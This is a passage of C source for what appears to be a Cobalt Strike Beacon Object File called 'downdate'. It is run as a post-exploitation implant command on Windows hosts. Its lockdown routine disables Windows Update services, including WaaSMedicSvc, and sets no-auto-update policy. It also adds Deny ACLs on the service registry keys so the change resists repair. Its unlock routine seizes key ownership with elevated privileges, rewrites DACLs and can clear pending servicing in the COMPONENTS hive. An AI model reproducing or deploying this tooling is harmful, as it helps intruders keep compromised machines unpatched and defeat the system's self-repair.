                uout("[-] Could not back up DACL for %s — skipped (safe mode for unlock)\n", nm);
                ADVAPI32$RegCloseKey(hk);
                continue;
            }
        }

        /* Record original Start in state.ini only when backing up this service for the first time */
        int fresh_acl_backup = !acl_existed_before;
        if (fresh_acl_backup) {
            char line[256]; int n = 0;
            const char *p1 = "svc.", *p2 = ".start=";
            while (*p1) line[n++] = *p1++;
            const char *q = nm; while (*q) line[n++] = *q++;
            while (*p2) line[n++] = *p2++;
            DWORD v = cur_start; char rev[16]; int r = 0;
            if (!v) rev[r++] = '0';
            while (v) { rev[r++] = (char)('0' + (v % 10)); v /= 10; }
            while (r) line[n++] = rev[--r];
            line[n++] = '\r'; line[n++] = '\n';
            DWORD w = 0;
            if (!KERNEL32$WriteFile(shf, line, (DWORD)n, &w, NULL) || w != (DWORD)n) {
                uout("[-] REFUSED: failed to write state.ini backup — aborting lockdown safely\n");
                ADVAPI32$RegCloseKey(hk);
                KERNEL32$CloseHandle(shf);
                return 0;
            }
        }

        /* Disable service in registry (bypasses SCM refusal on WaaSMedicSvc).
           Re-open with KEY_SET_VALUE first (before applying new Deny ACL) so repeat lockdown on
           already-locked keys stays clean and reports already-locked. */
        int start_ok = 1;
        int was_already = (cur_start == 4);
        if (cur_start != 4) {
            start_ok = reg_write_dword(HKEY_LOCAL_MACHINE, sk, "Start", 4);
        }

        DWORD scm_err = 0;
        int scm_disabled_now = scm_disable_service_now(nm, &scm_err);
        if (scm_disabled_now) {
            /* Record effective disabled via SCM only after Start=4 written; keep backup Start in state.ini unchanged */
        }
        /* Apply hard ACL Deny for Everyone on write/set-value/delete/create-subkey */
        int acl_ok = 1;
        if (!soft) {
            /* Build: original DACL with ONE Deny ACE (write values/create subkey/delete = 0x10006 for Everyone)
               prepended via official ACL APIs, preserving ALL original Allow ACEs (incl. WRITE_DAC/READ_CONTROL). */
            DWORD osz = 8192;
            BYTE *osd = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, osz + 64);
            if (osd) {
                LONG orc = ADVAPI32$RegGetKeySecurity(hk, DACL_SEC_INFO, osd, &osz);
                if (orc == 0) {
                    void *pacl = NULL; int present = 0, def = 0;
                    DWORD old_asz = 0;
                    if (ADVAPI32$GetSecurityDescriptorDacl(osd, &present, &pacl, &def) && present && pacl) {
                        unsigned short asz = 0, acnt = 0;
                        dd_memcpy(&asz, (BYTE *)pacl + 2, 2);
                        old_asz = (DWORD)asz;
                        (void)acnt;
                    }
                    DWORD acap = old_asz + 128;
                    BYTE *aclbuf = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, acap);
                    BYTE *rel_sd = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, acap + 256);
                    if (aclbuf && rel_sd) {
                        ADVAPI32$InitializeAcl(aclbuf, acap, 2 /* ACL_REVISION */);
                        BYTE wsid[32]; DWORD wsz = 12;
                        dd_memset(wsid, 0, sizeof(wsid));
                        if (!ADVAPI32$CreateWellKnownSid(1 /* WinWorldSid */, NULL, wsid, &wsz)) {
                            BYTE fwsid[12] = {1,1, 0,0,0,0,0,1, 0,0,0,0};
                            dd_memcpy(wsid, fwsid, 12);
                        }
                        int deny_added = ADVAPI32$AddAccessDeniedAce(aclbuf, 2, 0x00010006u, wsid);
                        int old_copied = 1;
                        if (old_asz > 8 && pacl) {
                            if (!ADVAPI32$AddAce(aclbuf, 2, 0xFFFFFFFFu /* MAXDWORD = append at end */, (BYTE *)pacl + 8, old_asz - 8))
                                old_copied = 0;
                        }
                        BYTE abs_sd[64];
                        dd_memset(abs_sd, 0, sizeof(abs_sd));
                        ADVAPI32$InitializeSecurityDescriptor(abs_sd, 1);
                        ADVAPI32$SetSecurityDescriptorDacl(abs_sd, 1, aclbuf, 0);
                        DWORD rel_len = acap + 256;
                        if (deny_added && old_copied && ADVAPI32$MakeSelfRelativeSD(abs_sd, rel_sd, &rel_len)) {
                            LONG acrc = ADVAPI32$RegSetKeySecurity(hk, DACL_SEC_INFO, rel_sd);
                            acl_ok = (acrc == 0);
                            if (!acl_ok) uout("    [!] RegSetKeySecurity(%s) rc=%ld\n", nm, (long)acrc);
                        } else acl_ok = 0;
                    } else acl_ok = 0;
                    if (aclbuf) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, aclbuf);
                    if (rel_sd) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, rel_sd);
                } else acl_ok = 0;
                KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, osd);
            } else acl_ok = 0;
        }
        ADVAPI32$RegCloseKey(hk);

        DWORD state_now = 0;
        /* Default: do NOT call blocking ControlService(STOP) — Start=4 (SCM+reg) + Deny ACL already blocks execution
           without risking hanging on SCM service-control lock. Optional via --stop-services (F_LK_STOP). */
        int stopped = 0;
        if (stop_flag) stopped = stop_service_best_effort(nm, &state_now);
        if (start_ok && acl_ok) locked_ok_cnt++; else lock_failed_cnt++;
        uout("[%s] %s: Start=4 %s | hard ACL %s | stop=%s state=%lu\n",
             (start_ok && acl_ok) ? "+" : "!",
             nm,
             was_already ? "(already locked)" : (start_ok ? "written" : "WRITE FAILED"),
             soft ? "skipped (soft)" : (acl_ok ? "applied" : "FAILED"),
             stopped ? "stopped/ok" : "no-stop",
             (unsigned long)state_now);
        uout("    SCM ChangeServiceConfig(DISABLED) %s (err=%lu)\n",
             scm_disabled_now ? "immediate-OK" : "refused (registry Start=4 + ACL will hold after reboot)", (unsigned long)scm_err);
    }

    /* Policy keys backup and set */
    DWORD pol_noauto = 0, pol_au = 0;
    int has_noauto = reg_read_dword(HKEY_LOCAL_MACHINE, au_sub, "NoAutoUpdate", &pol_noauto);
    int has_au = reg_read_dword(HKEY_LOCAL_MACHINE, au_sub, "AUOptions", &pol_au);
    if (need_pol_backup) {
        char line[200]; int n = 0;
        char tmp[64];
        /* write pol.NoAutoUpdate.exists + numeric val */
        dd_copy(line, "pol.NoAutoUpdate.exists=", sizeof(line)); n = (int)dd_strlen(line);
        line[n++] = (char)('0' + (has_noauto ? 1 : 0)); line[n++] = '\r'; line[n++] = '\n';
        DWORD w = 0;
        KERNEL32$WriteFile(shf, line, (DWORD)n, &w, NULL);

        n = 0; const char *pn1 = "pol.NoAutoUpdate.val="; while (*pn1) line[n++] = *pn1++;
        char rv1[16]; int rr1 = 0; DWORD vv1 = pol_noauto;
        if (!vv1) rv1[rr1++] = '0';
        while (vv1) { rv1[rr1++] = (char)('0' + (vv1 % 10)); vv1 /= 10; }
        while (rr1) line[n++] = rv1[--rr1];
        line[n++] = '\r'; line[n++] = '\n';
        KERNEL32$WriteFile(shf, line, (DWORD)n, &w, NULL);

        dd_copy(line, "pol.AUOptions.exists=", sizeof(line)); n = (int)dd_strlen(line);
        line[n++] = (char)('0' + (has_au ? 1 : 0)); line[n++] = '\r'; line[n++] = '\n';
        KERNEL32$WriteFile(shf, line, (DWORD)n, &w, NULL);

        /* store AUOptions numeric properly via helper loop */
        char rev[16]; int r = 0; DWORD v = pol_au;
        if (!v) rev[r++] = '0';
        while (v) { rev[r++] = (char)('0' + (v % 10)); v /= 10; }
        n = 0; const char *ph = "pol.AUOptions.val="; while (*ph) line[n++] = *ph++;
        while (r) line[n++] = rev[--r];
        line[n++] = '\r'; line[n++] = '\n';
        KERNEL32$WriteFile(shf, line, (DWORD)n, &w, NULL);
    }
    reg_write_dword(HKEY_LOCAL_MACHINE, au_sub, "NoAutoUpdate", 1);
    reg_write_dword(HKEY_LOCAL_MACHINE, au_sub, "AUOptions", 1);

    KERNEL32$CloseHandle(shf);
    uout("[*] Locked OK count: %d service(s) succeeded, %d failed/skipped.\n", locked_ok_cnt, lock_failed_cnt);
    if (locked_ok_cnt == 0 && lock_failed_cnt > 0) {
        uout("[-] Lockdown FAILED to lock any services (policy keys were written). Run unlock to revert policies.\n");
        return 0;
    }
    uout("[+] Windows Update lockdown applied (%s). Services are Start=4%s.\n",
         soft ? "SOFT" : "HARD", soft ? "" : " with Deny ACL on registry keys");
    uout("[*] Verify with: downdate info  |  Undo with: downdate unlock --confirm\n");
    return 1;
}



#define UL_ALL_ACCESS 0x000F003Fu
#define UL_REG_KEY_TYPE 4u
#define UL_OWNER_SEC_INFO 1u

typedef struct {
    const char *name;
    DWORD def_start;
} UlSvc;

static UlSvc ul_svcs[7] = {
    { "wuauserv", 3 }, { "UsoSvc", 3 }, { "WaaSMedicSvc", 3 }, { "BITS", 3 },
    { "DoSvc", 2 }, { "uhssvc", 3 }, { "CryptSvc", 2 }
};

static int ul_sub_path(const char *nm, char *out, size_t cap) {
    dd_copy(out, "SYSTEM\\CurrentControlSet\\Services\\", cap);
    dd_append(out, nm, cap);
    return 1;
}

static int ul_clean_key_acl(HKEY hk) {
    /* Write a brand-new clean, valid DACL from scratch (no dependency on old DACL readability):
       Allow Full Control (KEY_ALL_ACCESS=0xF003F) to SYSTEM and Administrators, Allow KEY_READ to Everyone. */
    BYTE *acl = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, 1024);
    BYTE *rel = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, 2048);
    if (!acl || !rel) {
        if (acl) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, acl);
        if (rel) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, rel);
        return 0;
    }
    ADVAPI32$InitializeAcl(acl, 1024, 2);
    BYTE sys_sid[16] = {1,1, 0,0,0,0,0,5, 18,0,0,0, 0,0,0,0};
    BYTE adm_sid[16] = {1,2, 0,0,0,0,0,5, 32,0,0,0, 0x20,0x02,0,0};
    BYTE eve_sid[12] = {1,1, 0,0,0,0,0,1, 0,0,0,0};
    int a1 = ADVAPI32$AddAccessAllowedAce(acl, 2, 0x000F003Fu, sys_sid);
    int a2 = ADVAPI32$AddAccessAllowedAce(acl, 2, 0x000F003Fu, adm_sid);
    int a3 = ADVAPI32$AddAccessAllowedAce(acl, 2, 0x00020019u /* KEY_READ */, eve_sid);

    int res = 0;
    if (a1 && a2 && a3 && ADVAPI32$IsValidAcl(acl)) {
        BYTE abs_sd[64]; dd_memset(abs_sd, 0, sizeof(abs_sd));
        ADVAPI32$InitializeSecurityDescriptor(abs_sd, 1);
        ADVAPI32$SetSecurityDescriptorDacl(abs_sd, 1, acl, 0);
        DWORD rl = 2048;
        if (ADVAPI32$MakeSelfRelativeSD(abs_sd, rel, &rl)) {
            LONG wrc = ADVAPI32$RegSetKeySecurity(hk, DACL_SEC_INFO, rel);
            if (wrc != 0) uout("    [!] RegSetKeySecurity fresh clean DACL rc=%ld\n", (long)wrc);
            res = (wrc == 0) ? 2 : 0;
        }
    }
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, acl);
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, rel);
    return res;
}

static void ul_take_owner_via_write_owner(const char *sub) {
    /* Direct RegOpenKeyEx with WRITE_OWNER (kernel bypasses DACL Deny for WRITE_OWNER when SeTakeOwnershipPrivilege held) */
    HKEY hk = NULL;
    LONG rc = ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, sub, 0, 0x00080000u /* WRITE_OWNER */, &hk);
    if (rc != 0) {
        /* Fallback via SetNamedSecurityInfo on MACHINE\ path */
        BYTE sys_sid[32]; DWORD ssz = 12;
        dd_memset(sys_sid, 0, sizeof(sys_sid));
        if (!ADVAPI32$CreateWellKnownSid(22, NULL, sys_sid, &ssz)) {
            BYTE fss[12] = {1,1,0,0,0,0,0,5,18,0,0,0}; dd_memcpy(sys_sid, fss, 12);
        }
        char objp[220];
        dd_copy(objp, "MACHINE\\", sizeof(objp)); dd_append(objp, sub, sizeof(objp));
        ADVAPI32$SetNamedSecurityInfoA(objp, UL_REG_KEY_TYPE, UL_OWNER_SEC_INFO, sys_sid, NULL, NULL, NULL);
        return;
    }
    BYTE sys_sid[32]; DWORD ssz = 12;
    dd_memset(sys_sid, 0, sizeof(sys_sid));
    ADVAPI32$CreateWellKnownSid(22, NULL, sys_sid, &ssz);
    BYTE abs_sd[64]; dd_memset(abs_sd, 0, sizeof(abs_sd));
    ADVAPI32$InitializeSecurityDescriptor(abs_sd, 1);
    ADVAPI32$SetSecurityDescriptorOwner(abs_sd, sys_sid, 0);
    BYTE rel_sd[80]; dd_memset(rel_sd, 0, sizeof(rel_sd));
    DWORD rl = sizeof(rel_sd);
    if (ADVAPI32$MakeSelfRelativeSD(abs_sd, rel_sd, &rl)) {
        LONG src = ADVAPI32$RegSetKeySecurity(hk, UL_OWNER_SEC_INFO, rel_sd);
        uout("    [*] Set owner via WRITE_OWNER handle rc=%ld\n", (long)src);
    }
    ADVAPI32$RegCloseKey(hk);
}

static int ul_open_clean_service_key(const char *sub, HKEY *out_hk, int *deny_removed) {
    HKEY hk = NULL;
    LONG rc = ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, sub, 0, 0x00060000u /* WRITE_DAC | READ_CONTROL */, &hk);
    if (rc == 2) return 0; /* key does not exist */
    if (rc != 0) {
        ul_take_owner_via_write_owner(sub);
        hk = NULL;
        rc = ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, sub, 0, 0x00060000u, &hk);
        if (rc != 0) {
            uout("    [!] Open WRITE_DAC|READ_CONTROL failed after WRITE_OWNER (rc=%ld)\n", (long)rc);
            return 0;
        }
    }
    int c = ul_clean_key_acl(hk);
    if (deny_removed) *deny_removed = (c == 2) ? 1 : 0;
    ADVAPI32$RegCloseKey(hk);
    hk = NULL;

    if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, sub, 0, KEY_SET_VALUE | KEY_READ, &hk) == 0 && hk) {
        *out_hk = hk; return 1;
    }
    if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, sub, 0, UL_ALL_ACCESS, &hk) == 0 && hk) {
        *out_hk = hk; return 1;
    }
    uout("    [!] Reopen with KEY_SET_VALUE|KEY_READ still failed on %s\n", sub);
    return 0;
}

static int ul_set_start_verified(const char *nm, const char *sub, DWORD target) {
    for (int attempt = 0; attempt < 3; attempt++) {
        reg_write_dword(HKEY_LOCAL_MACHINE, sub, "Start", target);
        scm_change_start_quiet(nm, target);
        DWORD chk = 0;
        if (reg_read_dword(HKEY_LOCAL_MACHINE, sub, "Start", &chk) && chk == target) return 1;
        HKEY hk = NULL; int dr = 0;
        if (ul_open_clean_service_key(sub, &hk, &dr)) ADVAPI32$RegCloseKey(hk);
    }
    DWORD chk = 0;
    return (reg_read_dword(HKEY_LOCAL_MACHINE, sub, "Start", &chk) && chk == target) ? 1 : 0;
}

static int ul_enable_scheduled_task(const char *task_path) {
    char cmd[520];
    dd_copy(cmd, "C:\\Windows\\System32\\schtasks.exe /Change /TN \"", sizeof(cmd));
    dd_append(cmd, task_path, sizeof(cmd));
    dd_append(cmd, "\" /Enable", sizeof(cmd));

    DD_STARTUPINFOA si; DD_PROCESS_INFORMATION pi;
    dd_memset(&si, 0, sizeof(si)); dd_memset(&pi, 0, sizeof(pi));
    si.cb = sizeof(si); si.dwFlags = 0x1; si.wShowWindow = 0;
    if (!KERNEL32$CreateProcessA(NULL, cmd, NULL, NULL, 0, 0x08000000u, NULL, NULL, &si, &pi))
        return 0;
    KERNEL32$WaitForSingleObject(pi.hProcess, 10000);
    DWORD code = 0xffffffffu;
    KERNEL32$GetExitCodeProcess(pi.hProcess, &code);
    KERNEL32$CloseHandle(pi.hProcess);
    KERNEL32$CloseHandle(pi.hThread);
    return code == 0 ? 1 : 0;
}

static int ul_dll_mz_ok(const char *fullpath) {
    HANDLE hf = KERNEL32$CreateFileA(fullpath, GENERIC_READ, 1 | 2, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf == INVALID_HANDLE_VALUE) return 0;
    BYTE b[2] = { 0, 0 }; DWORD r = 0;
    KERNEL32$ReadFile(hf, b, 2, &r, NULL);
    KERNEL32$CloseHandle(hf);
    return (r == 2 && b[0] == 'M' && b[1] == 'Z') ? 1 : 0;
}

static int ul_restore_dll(const char *dll_base, int verbose) {
    char pattern[120], full[300];
    dd_copy(pattern, "%SystemRoot%\\System32\\", sizeof(pattern));
    dd_append(pattern, dll_base, sizeof(pattern));
    if (!KERNEL32$ExpandEnvironmentStringsA(pattern, full, sizeof(full))) dd_copy(full, "C:\\Windows\\System32\\", sizeof(full));

    char stem[64];
    dd_copy(stem, dll_base, sizeof(stem));
    size_t sl = dd_strlen(stem);
    if (sl > 4 && dd_icmp(stem + sl - 4, ".dll") == 0) stem[sl - 4] = 0;

    if (ul_dll_mz_ok(full)) {
        if (verbose) uout("[OK] DLL %s present and MZ-valid\n", dll_base);
        return 1;
    }
    uout("[!] DLL %s missing or invalid PE — searching backup copies (_BAK/.bak/.old)...\n", dll_base);
    const char *sufs[3] = { "_BAK.dll", ".bak", ".old" };
    for (int i = 0; i < 3; i++) {
        char cand_p[300], cand[360];
        dd_copy(cand_p, "%SystemRoot%\\System32\\", sizeof(cand_p));
        dd_append(cand_p, stem, sizeof(cand_p));
        dd_append(cand_p, sufs[i], sizeof(cand_p));
        cand[0] = 0;
        KERNEL32$ExpandEnvironmentStringsA(cand_p, cand, sizeof(cand));
        if (file_exists(cand)) {
            enable_priv("SeTakeOwnershipPrivilege");
            enable_priv("SeRestorePrivilege");
            if (KERNEL32$CopyFileA(cand, full, 0) && ul_dll_mz_ok(full)) {
                uout("[+] Restored DLL %s from %s\n", dll_base, cand);
                return 1;
            } else {
                uout("[!] Found %s but copy failed (gle=%lu)\n", cand, (unsigned long)KERNEL32$GetLastError());
            }
        }
    }
    uout("[-] Could not auto-restore DLL %s (not found in System32 or backups)\n", dll_base);
    return 0;
}

static void ul_del_reg_val(HKEY root, const char *sub, const char *val) {
    HKEY h = NULL;
    if (ADVAPI32$RegCreateKeyExA(root, sub, 0, NULL, 0, KEY_WRITE, NULL, &h, NULL) == 0 && h) {
        ADVAPI32$RegDeleteValueA(h, val);
        ADVAPI32$RegCloseKey(h);
    }
}

static int ul_strong_main(int dry, int light, int clear_pending) {
    if (!BeaconIsAdmin()) {
        uout("[-] REFUSED: downdate unlock requires an elevated Administrator token.\n");
        return 0;
    }
    if (dry) {
        uout("[*] UNLOCK %s DRY-RUN: would strip all Deny ACEs on update service keys (with ownership recovery), restore Start via registry+SCM with read-back verify, clean blocking WU policies, check/repair WU DLLs and enable WU scheduled tasks.\n",
             light ? "LIGHT" : "STRONG");
        return 1;
    }

    enable_priv("SeTakeOwnershipPrivilege");
    enable_priv("SeRestorePrivilege");
    enable_priv("SeSecurityPrivilege");
    enable_priv("SeBackupPrivilege");

    char st_path[600], au_sub[160];
    dd_copy(st_path, LK_STATE, sizeof(st_path));
    dd_copy(au_sub, "SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate\\AU", sizeof(au_sub));
    char *sbuf = NULL; DWORD rlen = 0;
    if (file_exists(st_path)) {
        HANDLE sf = KERNEL32$CreateFileA(st_path, GENERIC_READ, 1, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (sf != INVALID_HANDLE_VALUE) {
            sbuf = (char *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, 32768);
            if (sbuf) KERNEL32$ReadFile(sf, sbuf, 32700, &rlen, NULL);
            KERNEL32$CloseHandle(sf);
        }
    }

    int ok_services = 0, present_services = 0, deny_cleaned = 0;
    for (int i = 0; i < 7; i++) {
        const char *nm = ul_svcs[i].name;
        char sub[160]; ul_sub_path(nm, sub, sizeof(sub));
        HKEY precheck = NULL;
        if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, sub, 0, KEY_READ, &precheck) == 2) {
            /* Confirm key truly absent (not just Deny ACL) via RegOpenKeyEx WRITE_OWNER bypass */
            HKEY woh = NULL;
            if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, sub, 0, 0x00080000u, &woh) != 0) {
                uout("[*] %-14s: not present — skipped\n", nm);
                continue;
            }
            if (woh) ADVAPI32$RegCloseKey(woh);
        } else if (precheck) ADVAPI32$RegCloseKey(precheck);

        /* Determine target Start: backup value 1..3 wins (never keep 4 from backup), else module default */
        DWORD target = ul_svcs[i].def_start, bstart = 0;
        if (sbuf) {
            char pref[64];
            dd_copy(pref, "svc.", sizeof(pref)); dd_append(pref, nm, sizeof(pref)); dd_append(pref, ".start=", sizeof(pref));
            if (parse_uint_line(sbuf, rlen, pref, &bstart) && bstart >= 1 && bstart <= 3) target = bstart;
        }

        HKEY hk = NULL; int deny_hit = 0;
        int opened = ul_open_clean_service_key(sub, &hk, &deny_hit);
        if (!opened) {
            /* Distinguish absent key (rc=2 on normal open) from real open failure */
            HKEY probe = NULL;
            LONG prc = ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, sub, 0, KEY_READ, &probe);
            if (prc == 2) uout("[*] %-14s: not present — skipped\n", nm);
            else { uout("[-] %-14s: FAILED to open service key after ownership recovery (probe rc=%ld)\n", nm, (long)prc); continue; }
            if (prc == 0 && probe) ADVAPI32$RegCloseKey(probe);
            continue;
        }
        present_services++;
        if (deny_hit) deny_cleaned++;

        int st_ok = ul_set_start_verified(nm, sub, target);

        /* Restore TrustedInstaller start type cleanly or leave to desired target — also keep TrustedInstaller non-disabled */
        ADVAPI32$RegCloseKey(hk);

        /* Restore original key owner from backup SD (best-effort, after ACL clean) */
        if (light || sbuf) {
            char acl_file[600];
            dd_copy(acl_file, LK_DIR "\\acl_", sizeof(acl_file)); dd_append(acl_file, nm, sizeof(acl_file)); dd_append(acl_file, ".bin", sizeof(acl_file));
            if (file_exists(acl_file)) {
                HANDLE af = KERNEL32$CreateFileA(acl_file, GENERIC_READ, 1, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
                if (af != INVALID_HANDLE_VALUE) {
                    BYTE *sd = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, 65536);
                    DWORD ar = 0;
                    if (sd && KERNEL32$ReadFile(af, sd, 65000, &ar, NULL) && ar > 16) {
                        void *owner = NULL; int odef = 0;
                        if (ADVAPI32$GetSecurityDescriptorOwner(sd, &owner, &odef) && owner) {
                            char objp[220];
                            dd_copy(objp, "MACHINE\\", sizeof(objp)); dd_append(objp, sub, sizeof(objp));
                            ADVAPI32$SetNamedSecurityInfoA(objp, UL_REG_KEY_TYPE, UL_OWNER_SEC_INFO, owner, NULL, NULL, NULL);
                        }
                    }
                    if (sd) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, sd);
                    KERNEL32$CloseHandle(af);
                }
            }
        }

        /* Final independent read-back */
        DWORD final_st = 0;
        int verified = reg_read_dword(HKEY_LOCAL_MACHINE, sub, "Start", &final_st) && final_st != 4 && final_st == target;
        if (verified && st_ok) ok_services++;
        uout("[%s] %-14s: Start=%lu (wanted %lu)%s — %s\n", verified ? "+" : "!", nm,
             (unsigned long)final_st, (unsigned long)target,
             verified ? "" : " (NOT VERIFIED)", verified ? "unlocked & verified" : "CHECK FAILED");
    }

    /* Ensure TrustedInstaller not left disabled (needed by CBS/servicing during updates) */
    {
        char tisub[160] = "SYSTEM\\CurrentControlSet\\Services\\TrustedInstaller";
        DWORD tist = 0;
        if (reg_read_dword(HKEY_LOCAL_MACHINE, tisub, "Start", &tist) && tist == 4) {
            reg_write_dword(HKEY_LOCAL_MACHINE, tisub, "Start", 3);
            scm_change_start_quiet("TrustedInstaller", 3);
            uout("[+] TrustedInstaller was Disabled (4) — restored to Manual (3) for CBS servicing\n");
        }
    }

    /* Blocking AU / WindowsUpdate policy cleanup (with backup-aware AUOptions handling) */
    int pol_clean = 1;
    ul_del_reg_val(HKEY_LOCAL_MACHINE, au_sub, "NoAutoUpdate");
    DWORD chk_nv = 0;
    if (reg_read_dword(HKEY_LOCAL_MACHINE, au_sub, "NoAutoUpdate", &chk_nv)) pol_clean = 0;

    int restore_au = 0; DWORD au_val = 4;
    if (sbuf) {
        DWORD ex = 0, v = 0;
        if (parse_uint_line(sbuf, rlen, "pol.AUOptions.exists=", &ex) && ex == 1 &&
            parse_uint_line(sbuf, rlen, "pol.AUOptions.val=", &v) && v >= 2 && v <= 4) {
            restore_au = 1; au_val = v;
        }
    }
    if (restore_au) reg_write_dword(HKEY_LOCAL_MACHINE, au_sub, "AUOptions", au_val);
    else ul_del_reg_val(HKEY_LOCAL_MACHINE, au_sub, "AUOptions");

    const char *wu_pol = "SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate";
    ul_del_reg_val(HKEY_LOCAL_MACHINE, wu_pol, "SetDisableUXWUAccess");
    ul_del_reg_val(HKEY_LOCAL_MACHINE, wu_pol, "DisableWindowsUpdateAccess");

    uout("[%s] Policy cleanup: NoAutoUpdate %s, AUOptions %s\n",
         pol_clean ? "+" : "!", pol_clean ? "removed & verified" : "STILL PRESENT",
         restore_au ? "restored from pre-lockdown backup" : "cleared (system default)");

    /* Report WSUS status for operator clarity */
    {
        char wuserver[200]; wuserver[0] = 0; DWORD usews = 0;
        reg_read_sz(HKEY_LOCAL_MACHINE, au_sub, "WUServer", wuserver, sizeof(wuserver));
        reg_read_dword(HKEY_LOCAL_MACHINE, au_sub, "UseWUServer", &usews);
        if (usews == 1 && wuserver[0])
            uout("[*] Note: WSUS policy active (UseWUServer=1, %s) — Windows Update will pull approved updates from this WSUS (domain GPO).\n", wuserver);
        else
            uout("[*] Update source: default Windows Update (no local WSUS policy override).\n");
    }

    /* DLL integrity & _BAK restore */
    int dll_ok = 1;
    dll_ok &= ul_restore_dll("wuaueng.dll", 1);
    dll_ok &= ul_restore_dll("wuapi.dll", 1);
    dll_ok &= ul_restore_dll("WaaSMedicSvc.dll", 1);

    /* Re-enable key Windows Update / UpdateOrchestrator / WaaSMedic scheduled tasks */
    int tasks_ok = 0;
    const char *tasks[8] = {
        "\\Microsoft\\Windows\\WindowsUpdate\\Scheduled Start",
        "\\Microsoft\\Windows\\UpdateOrchestrator\\Schedule Scan",
        "\\Microsoft\\Windows\\UpdateOrchestrator\\Schedule Work",
        "\\Microsoft\\Windows\\UpdateOrchestrator\\USO_UxBroker",
        "\\Microsoft\\Windows\\UpdateOrchestrator\\Refresh Settings",
        "\\Microsoft\\Windows\\WaaSMedic\\PerformRemediation",
        "\\Microsoft\\Windows\\WaaSMedic\\Update",
        "\\Microsoft\\Windows\\WindowsUpdate\\Scheduled Start",
    };
    for (int i = 0; i < 7; i++) if (ul_enable_scheduled_task(tasks[i])) tasks_ok++;
    (void)tasks[7];
    uout("[+] Scheduled tasks enabled: %d/7 key WU/Orchestrator/Medic tasks responded OK\n", tasks_ok);

    /* Clear our leftover Deny ACLs/poqexec pending if requested */
    if (clear_pending) {
        ul_del_reg_val(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\SideBySide\\Configuration", "PoqexecCmdline");
        enable_priv("SeBackupPrivilege"); enable_priv("SeRestorePrivilege");
        LONG lrc = ADVAPI32$RegLoadKeyA(HKEY_LOCAL_MACHINE, "COMPONENTS", "C:\\Windows\\System32\\config\\COMPONENTS");
        if (lrc == 0 || lrc == 183) {
            HKEY ch = NULL;
            if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, "COMPONENTS", 0, KEY_SET_VALUE, &ch) == 0 && ch) {
                ADVAPI32$RegDeleteValueA(ch, "PendingXmlIdentifier");
                ADVAPI32$RegCloseKey(ch);
            }
        }
        uout("[+] Cleared PoqexecCmdline and PendingXmlIdentifier (no pending servicing will run at next boot)\n");
    }

    /* Best-effort trigger-start of core update services now */
    {
        const char *start_now[3] = { "CryptSvc", "BITS", "wuauserv" };
        HANDLE scm = ADVAPI32$OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
        if (scm) {
            for (int i = 0; i < 3; i++) {
                HANDLE svc = ADVAPI32$OpenServiceA(scm, start_now[i], 0x10u /* SERVICE_START */);
                if (svc) {
                    ADVAPI32$StartServiceA(svc, 0, NULL);
                    ADVAPI32$CloseServiceHandle(svc);
                }
            }
            ADVAPI32$CloseServiceHandle(scm);
        }
    }

    if (sbuf) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, sbuf);

    uout("\n============================================================\n");
    if (ok_services == present_services && present_services > 0 && pol_clean && dll_ok)
        uout("[+] UNLOCK VERIFIED PASS (%d/%d services Start!=4 & read-back verified, policies clean, WU DLLs valid)\n", ok_services, present_services);
    else
        uout("[!] UNLOCK PARTIAL: services OK %d/%d, policies_clean=%d, dlls_ok=%d — review lines marked FAIL above\n",
             ok_services, present_services, pol_clean, dll_ok);
    uout("============================================================\n");
    return (ok_services == present_services && pol_clean) ? 1 : 0;
}

void go(char *args, int alen) {
    datap p;
    BeaconDataParse(&p, args, alen);
    int cmd = CMD_INFO, flags = 0, timeout = 5, count = 0, ubr = 0;
    if (BeaconDataLength(&p) >= 4) cmd = BeaconDataInt(&p);
    if (BeaconDataLength(&p) >= 4) flags = BeaconDataInt(&p);
    if (BeaconDataLength(&p) >= 4) timeout = BeaconDataInt(&p);

    char backup_dir[520], out_dir[520], sbuild[64];
    backup_dir[0] = out_dir[0] = sbuild[0] = 0;
    int n = 0;
    if (BeaconDataLength(&p) > 0) {
        char *s = BeaconDataExtract(&p, &n);
        if (s && n > 0) { int c = n < 519 ? n : 519; dd_memcpy(backup_dir, s, c); backup_dir[c] = 0; }
    }
    if (BeaconDataLength(&p) > 0) {
